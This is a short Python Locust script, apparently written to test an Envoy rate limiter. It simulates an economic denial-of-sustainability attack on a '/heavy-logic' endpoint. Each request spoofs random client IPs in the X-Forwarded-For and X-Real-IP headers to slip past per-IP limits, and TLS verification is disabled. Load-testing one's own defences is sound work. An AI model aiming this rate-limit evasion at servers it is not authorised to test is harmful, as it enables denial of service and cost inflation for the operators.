import random
import urllib3
from locust import HttpUser, task, constant_pacing, LoadTestShape

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


class EDoSAttacker(HttpUser):
    wait_time = constant_pacing(1)
    
    def _random_ip(self):
        """Generate a random public IP address for spoofing."""
        return f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"


    @task
    def attack_heavy_endpoint(self):
        spoofed_ip = self._random_ip()
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            "X-Forwarded-For": spoofed_ip,
            "X-Real-IP": spoofed_ip,
        }
        with self.client.get(
            "/heavy-logic", headers=headers, verify=False, catch_response=True
        ) as response:
            if response.status_code == 200:
                response.success()
            elif response.status_code == 429:
                response.failure(f"Blocked by Envoy (429 Too Many Requests)")
            else:
                response.failure(
                    f"Unexpected status code: {response.status_code}"
                )